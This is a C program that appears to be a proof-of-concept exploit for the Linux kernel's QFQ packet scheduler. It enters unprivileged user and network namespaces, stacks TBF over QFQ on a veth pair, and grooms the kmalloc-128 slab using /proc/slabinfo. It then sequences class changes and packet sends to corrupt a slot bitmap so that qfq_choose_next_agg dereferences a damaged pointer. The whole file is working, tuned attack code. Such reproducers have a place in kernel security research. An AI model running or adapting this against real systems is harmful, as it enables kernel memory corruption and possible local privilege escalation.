/* TBF over QFQ, then a backward slot rotation.
 *
 * Enter a user and network namespace, the same shape as unshare -Urn.
 * Add a veth, a token-bucket parent, and QFQ underneath. One anchor class
 * stays in service while another group keeps an old finish time. Class
 * changes and packet sends then rotate that group's slot bitmap backward
 * and remove an aggregate whose slot offset falls past the bitmap. The
 * next dequeue reads the damaged pointer from qfq_choose_next_agg, under
 * tbf_dequeue and packet_sendmsg.
 *
 *   qfq-rotate [pre gap final]
 *
 * pre, gap, and final are dequeue counts. The defaults are the counts
 * that leave qfq_choose_next_agg reading the damaged pointer. Filler
 * classes occupy the partial kmalloc slab first, so those aggregates
 * start at a fixed offset on a fresh slab.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <linux/netlink.h>
#include <linux/pkt_sched.h>
#include <linux/rtnetlink.h>
#include <linux/veth.h>
#include <net/if.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <unistd.h>

#define H_TBF 0x00010000u
#define H_QFQ 0x00020000u
#define CLASS(n) (H_QFQ | (unsigned)(n))
#define PKT 512

#define CLS_K 1
#define CLS_D 2
#define CLS_A 3
#define CLS_C 4
#define CLS_B 5

static int seqno;
static int nlfd;
static int pktfd = -1;
static int ifindex;
static unsigned long long tx_base;
static unsigned long long sent_frames;

static void fail(const char *msg)
{
	printf("FAIL %s\n", msg);
	exit(1);
}

static void fail_errno(const char *msg)
{
	printf("FAIL %s: %s\n", msg, strerror(errno));
	exit(1);
}

struct buf {
	unsigned char data[8192];
	int len;
};

static void bhdr(struct buf *b, int type, int flags, const void *hdr, int hlen)
{
	struct nlmsghdr *nh;

	memset(b, 0, sizeof(*b));
	nh = (struct nlmsghdr *)b->data;
	nh->nlmsg_type = type;
	nh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK | flags;
	nh->nlmsg_seq = ++seqno;
	memcpy(NLMSG_DATA(nh), hdr, (size_t)hlen);
	b->len = NLMSG_ALIGN(NLMSG_LENGTH(hlen));
	nh->nlmsg_len = (unsigned int)b->len;
}

static void badd(struct buf *b, int type, const void *data, int dlen)
{
	struct nlattr *na;
	int pad = NLA_ALIGN(NLA_HDRLEN + dlen);

	if (b->len + pad > (int)sizeof(b->data))
		fail("netlink message grew past the buffer");
	na = (struct nlattr *)(b->data + b->len);
	memset(na, 0, (size_t)pad);
	na->nla_type = type;
	na->nla_len = NLA_HDRLEN + dlen;
	if (dlen > 0)
		memcpy((unsigned char *)na + NLA_HDRLEN, data, (size_t)dlen);
	b->len += pad;
	((struct nlmsghdr *)b->data)->nlmsg_len = (unsigned int)b->len;
}

static void braw(struct buf *b, const void *data, int dlen)
{
	int pad = NLA_ALIGN(dlen);

	if (b->len + pad > (int)sizeof(b->data))
		fail("netlink message grew past the buffer");
	memset(b->data + b->len, 0, (size_t)pad);
	memcpy(b->data + b->len, data, (size_t)dlen);
	b->len += pad;
	((struct nlmsghdr *)b->data)->nlmsg_len = (unsigned int)b->len;
}

static int bnest(struct buf *b, int type)
{
	int at = b->len;

	badd(b, type | NLA_F_NESTED, NULL, 0);
	return at;
}

static void bnest_end(struct buf *b, int at)
{
	struct nlattr *na = (struct nlattr *)(b->data + at);

	na->nla_len = (unsigned short)(b->len - at);
}

static void talk(struct buf *b, const char *what)
{
	struct sockaddr_nl addr = { .nl_family = AF_NETLINK };
	struct nlmsghdr *nh;
	char resp[4096];
	ssize_t n;
	int err;

	if (sendto(nlfd, b->data, (size_t)b->len, 0,
		   (struct sockaddr *)&addr, sizeof(addr)) < 0)
		fail_errno(what);
	for (;;) {
		n = recv(nlfd, resp, sizeof(resp), 0);
		if (n < 0) {
			if (errno == EINTR)
				continue;
			fail_errno(what);
		}
		if (n < (ssize_t)NLMSG_HDRLEN)
			fail(what);
		nh = (struct nlmsghdr *)resp;
		if (nh->nlmsg_seq != (unsigned int)seqno)
			continue;
		if (nh->nlmsg_type == NLMSG_ERROR) {
			struct nlmsgerr *e = NLMSG_DATA(nh);

			if (nh->nlmsg_len < NLMSG_LENGTH(sizeof(*e)))
				fail(what);
			err = e->error;
			if (err == 0)
				return;
			errno = -err;
			fail_errno(what);
		}
		if (nh->nlmsg_type == NLMSG_DONE)
			return;
	}
}

static void write_exact(const char *path, const char *text)
{
	size_t len = strlen(text);
	ssize_t n;
	int fd = open(path, O_WRONLY);

	if (fd < 0)
		fail_errno(path);
	n = write(fd, text, len);
	if (n < 0 || (size_t)n != len)
		fail_errno(path);
	if (close(fd) != 0)
		fail_errno(path);
}

static void enter_private_net(void)
{
	if (unshare(CLONE_NEWUSER) != 0)
		fail_errno("unshare user");
	write_exact("/proc/self/setgroups", "deny");
	write_exact("/proc/self/uid_map", "0 0 1\n");
	write_exact("/proc/self/gid_map", "0 0 1\n");
	if (unshare(CLONE_NEWNET) != 0)
		fail_errno("unshare net");
	printf("qfq-slot-rotation: unshare\n");
}

static void netlink_open(void)
{
	struct sockaddr_nl local = { .nl_family = AF_NETLINK };
	struct timeval tv = { .tv_sec = 5 };

	nlfd = socket(AF_NETLINK, SOCK_RAW, NETLINK_ROUTE);
	if (nlfd < 0)
		fail_errno("netlink socket");
	if (setsockopt(nlfd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv)) != 0)
		fail_errno("receive timeout");
	if (bind(nlfd, (struct sockaddr *)&local, sizeof(local)) != 0)
		fail_errno("bind");
}

static void add_veth(void)
{
	struct ifinfomsg ifm = { .ifi_family = AF_UNSPEC };
	struct buf b;
	int info, data, peer;
	uint32_t qlen = 1000;

	bhdr(&b, RTM_NEWLINK, NLM_F_CREATE | NLM_F_EXCL, &ifm, sizeof(ifm));
	badd(&b, IFLA_IFNAME, "v0", 3);
	badd(&b, IFLA_TXQLEN, &qlen, sizeof(qlen));
	info = bnest(&b, IFLA_LINKINFO);
	badd(&b, IFLA_INFO_KIND, "veth", 5);
	data = bnest(&b, IFLA_INFO_DATA);
	peer = bnest(&b, VETH_INFO_PEER);
	{
		struct ifinfomsg peer_ifm = { .ifi_family = AF_UNSPEC };

		/* The peer payload begins with the link header, not an attribute. */
		braw(&b, &peer_ifm, sizeof(peer_ifm));
	}
	badd(&b, IFLA_IFNAME, "v1", 3);
	badd(&b, IFLA_TXQLEN, &qlen, sizeof(qlen));
	bnest_end(&b, peer);
	bnest_end(&b, data);
	bnest_end(&b, info);
	talk(&b, "add veth");
}

static void if_up(const char *name)
{
	struct ifreq ifr;
	int fd = socket(AF_INET, SOCK_DGRAM, 0);

	if (fd < 0)
		fail_errno("inet socket");
	memset(&ifr, 0, sizeof(ifr));
	snprintf(ifr.ifr_name, sizeof(ifr.ifr_name), "%s", name);
	if (ioctl(fd, SIOCGIFFLAGS, &ifr) != 0)
		fail_errno(name);
	ifr.ifr_flags |= IFF_UP;
	if (ioctl(fd, SIOCSIFFLAGS, &ifr) != 0)
		fail_errno(name);
	close(fd);
}

static void add_tbf(unsigned burst)
{
	struct tcmsg tc = {
		.tcm_family = AF_UNSPEC,
		.tcm_ifindex = ifindex,
		.tcm_parent = TC_H_ROOT,
		.tcm_handle = H_TBF,
	};
	struct tc_tbf_qopt qopt;
	struct buf b;
	int opt;
	uint32_t burst_attr = burst;
	uint64_t rate64 = 1;
	int flags = NLM_F_CREATE | NLM_F_REPLACE;

	memset(&qopt, 0, sizeof(qopt));
	qopt.rate.linklayer = TC_LINKLAYER_ETHERNET;
	qopt.rate.rate = 1;
	qopt.limit = 1000000;
	qopt.buffer = 1000000;
	qopt.mtu = 1000000;
	bhdr(&b, RTM_NEWQDISC, flags, &tc, sizeof(tc));
	badd(&b, TCA_KIND, "tbf", 4);
	opt = bnest(&b, TCA_OPTIONS);
	badd(&b, TCA_TBF_PARMS, &qopt, sizeof(qopt));
	badd(&b, TCA_TBF_RATE64, &rate64, sizeof(rate64));
	badd(&b, TCA_TBF_BURST, &burst_attr, sizeof(burst_attr));
	bnest_end(&b, opt);
	talk(&b, "tbf");
}

static void add_qfq(void)
{
	struct tcmsg tc = {
		.tcm_family = AF_UNSPEC,
		.tcm_ifindex = ifindex,
		.tcm_parent = H_TBF | 1,
		.tcm_handle = H_QFQ,
	};
	struct buf b;

	bhdr(&b, RTM_NEWQDISC, NLM_F_CREATE | NLM_F_REPLACE, &tc, sizeof(tc));
	badd(&b, TCA_KIND, "qfq", 4);
	talk(&b, "qfq");
}

static void add_class(unsigned minor, uint32_t weight, uint32_t lmax)
{
	struct tcmsg tc = {
		.tcm_family = AF_UNSPEC,
		.tcm_ifindex = ifindex,
		.tcm_parent = H_QFQ,
		.tcm_handle = CLASS(minor),
	};
	struct buf b;
	int opt;

	bhdr(&b, RTM_NEWTCLASS, NLM_F_CREATE | NLM_F_REPLACE, &tc, sizeof(tc));
	badd(&b, TCA_KIND, "qfq", 4);
	opt = bnest(&b, TCA_OPTIONS);
	badd(&b, TCA_QFQ_WEIGHT, &weight, sizeof(weight));
	badd(&b, TCA_QFQ_LMAX, &lmax, sizeof(lmax));
	bnest_end(&b, opt);
	talk(&b, "class");
}

static void kmalloc128_counts(int *active, int *num)
{
	FILE *f;
	char line[256];

	f = fopen("/proc/slabinfo", "r");
	if (!f)
		fail("slabinfo");
	while (fgets(line, sizeof(line), f)) {
		if (sscanf(line, "kmalloc-128 %d %d", active, num) == 2) {
			fclose(f);
			return;
		}
	}
	fclose(f);
	fail("kmalloc-128 missing");
}

/* Occupy every free kmalloc-128 object, then one more class and its
 * aggregate, so the classes below start at a fixed offset on a new slab.
 */
static void place_on_fresh_slab(void)
{
	int active, num, need, weight, in_agg, minor;

	kmalloc128_counts(&active, &num);
	need = (num - active) + 2;
	if (need < 2)
		fail("kmalloc-128 freelist");
	weight = 2;
	in_agg = 0;
	minor = 30;
	while (need > 0) {
		if (in_agg == 8) {
			weight++;
			in_agg = 0;
		}
		/* A new aggregate takes two objects. Stay on the current one
		 * when a single object remains.
		 */
		if (in_agg == 0 && need == 1)
			fail("kmalloc-128 drain");
		add_class((unsigned)minor, (uint32_t)weight, 512);
		minor++;
		if (in_agg == 0)
			need -= 2;
		else
			need -= 1;
		in_agg++;
	}
	printf("qfq-slot-rotation: placed slab\n");
}

static void graft_fifo(unsigned minor)
{
	struct tcmsg tc = {
		.tcm_family = AF_UNSPEC,
		.tcm_ifindex = ifindex,
		.tcm_parent = CLASS(minor),
		.tcm_handle = 0x00300000u,
	};
	struct tc_fifo_qopt fifo = { .limit = 1000 };
	struct buf b;

	bhdr(&b, RTM_NEWQDISC, NLM_F_CREATE | NLM_F_REPLACE, &tc, sizeof(tc));
	badd(&b, TCA_KIND, "pfifo", 6);
	badd(&b, TCA_OPTIONS, &fifo, sizeof(fifo));
	talk(&b, "graft");
}

static void open_packet(void)
{
	struct sockaddr_ll addr = {
		.sll_family = AF_PACKET,
		.sll_protocol = htons(ETH_P_ALL),
		.sll_ifindex = ifindex,
	};

	pktfd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
	if (pktfd < 0)
		fail_errno("packet socket");
	if (bind(pktfd, (struct sockaddr *)&addr, sizeof(addr)) != 0)
		fail_errno("packet bind");
}

static unsigned long long tx_packets(void)
{
	struct {
		struct nlmsghdr nl;
		struct ifinfomsg ifm;
	} req;
	struct {
		struct nlmsghdr nl;
		struct ifinfomsg ifm;
		char buf[2048];
	} ans;
	struct nlattr *attr;
	int len;
	struct rtnl_link_stats64 *stats;

	memset(&req, 0, sizeof(req));
	req.nl.nlmsg_len = sizeof(req);
	req.nl.nlmsg_type = RTM_GETLINK;
	req.nl.nlmsg_flags = NLM_F_REQUEST;
	req.nl.nlmsg_seq = ++seqno;
	req.ifm.ifi_family = AF_UNSPEC;
	req.ifm.ifi_index = ifindex;
	if (send(nlfd, &req, sizeof(req), 0) != (ssize_t)sizeof(req))
		fail_errno("getlink");
	len = recv(nlfd, &ans, sizeof(ans), 0);
	if (len < (int)NLMSG_LENGTH(sizeof(ans.ifm)))
		fail("getlink short");
	if (ans.nl.nlmsg_type == NLMSG_ERROR)
		fail("getlink error");
	attr = (struct nlattr *)((char *)&ans + NLMSG_LENGTH(sizeof(ans.ifm)));
	len = (int)ans.nl.nlmsg_len - (int)NLMSG_LENGTH(sizeof(ans.ifm));
	while (len >= (int)sizeof(*attr) && attr->nla_len >= sizeof(*attr) &&
	       (int)attr->nla_len <= len) {
		if ((attr->nla_type & NLA_TYPE_MASK) == IFLA_STATS64 &&
		    attr->nla_len >= sizeof(*attr) + sizeof(*stats)) {
			stats = (struct rtnl_link_stats64 *)((char *)attr +
							      sizeof(*attr));
			return stats->tx_packets;
		}
		len -= NLA_ALIGN(attr->nla_len);
		attr = (struct nlattr *)((char *)attr + NLA_ALIGN(attr->nla_len));
	}
	fail("getlink has no stats");
	return 0;
}

static void send_class(unsigned minor)
{
	unsigned char frame[PKT];
	struct sockaddr_ll addr;
	int prio = (int)CLASS(minor);
	ssize_t n;

	if (setsockopt(pktfd, SOL_SOCKET, SO_PRIORITY, &prio, sizeof(prio)) != 0)
		fail_errno("SO_PRIORITY");
	memset(frame, 0, sizeof(frame));
	memset(frame, 0xff, 12);
	frame[12] = 0x08;
	frame[13] = 0x00;
	memset(&addr, 0, sizeof(addr));
	addr.sll_family = AF_PACKET;
	addr.sll_ifindex = ifindex;
	addr.sll_halen = 6;
	memset(addr.sll_addr, 0xff, 6);
	addr.sll_protocol = htons(ETH_P_IP);
	n = sendto(pktfd, frame, sizeof(frame), 0,
		   (struct sockaddr *)&addr, sizeof(addr));
	if (n != PKT)
		fail_errno("send");
	sent_frames++;
}

static void phase(const char *name)
{
	printf("qfq-slot-rotation: phase %s tx=%llu sent=%llu\n",
	       name, tx_packets() - tx_base, sent_frames);
	fflush(stdout);
}

static void arm(unsigned packets)
{
	add_tbf(packets * PKT);
}

int main(int argc, char **argv)
{
	int pre = 62;
	int gap = 6;
	int final = 80;
	int i;

	setvbuf(stdout, NULL, _IONBF, 0);
	if (argc == 4) {
		pre = atoi(argv[1]);
		gap = atoi(argv[2]);
		final = atoi(argv[3]);
	} else if (argc != 1) {
		fail("usage: qfq-rotate [pre gap final]");
	}
	if (pre < 1 || gap < 1 || final < 1)
		fail("counts must be positive");

	enter_private_net();
	netlink_open();
	add_veth();
	ifindex = (int)if_nametoindex("v0");
	if (ifindex == 0)
		fail("v0 has no index");
	if_up("v0");
	if_up("v1");
	/* Three packets of tokens, which is above the device mtu. */
	arm(3);
	add_qfq();
	place_on_fresh_slab();
	/* The anchor and the old group are the only ones that dequeue. */
	add_class(CLS_K, 1, 65535);
	add_class(CLS_D, 32, 512);
	open_packet();
	tx_base = tx_packets();

	/*
	 * Spend the initial bucket on the anchor and leave one packet
	 * peeked, so later sends queue until the bucket is refilled.
	 */
	for (i = 0; i < 4; i++)
		send_class(CLS_K);
	phase("prime");
	send_class(CLS_D);
	for (i = 0; i < 160; i++)
		send_class(CLS_K);
	phase("preload");

	arm((unsigned)pre);
	send_class(CLS_K);
	phase("advance");

	add_class(CLS_A, 64, 512);
	send_class(CLS_A);
	graft_fifo(CLS_A);
	phase("purge-a");

	add_class(CLS_C, 256, 2048);
	send_class(CLS_C);
	arm((unsigned)gap);
	send_class(CLS_K);
	phase("gap");

	add_class(CLS_B, 128, 1024);
	send_class(CLS_B);
	send_class(CLS_A);
	phase("reactivate");

	add_class(CLS_B, 1, 1024);
	phase("drop-b");

	arm((unsigned)final);
	send_class(CLS_K);
	phase("final");
	printf("qfq-slot-rotation: done pre=%d gap=%d final=%d tx=%llu\n",
	       pre, gap, final, tx_packets() - tx_base);
	return 0;
}
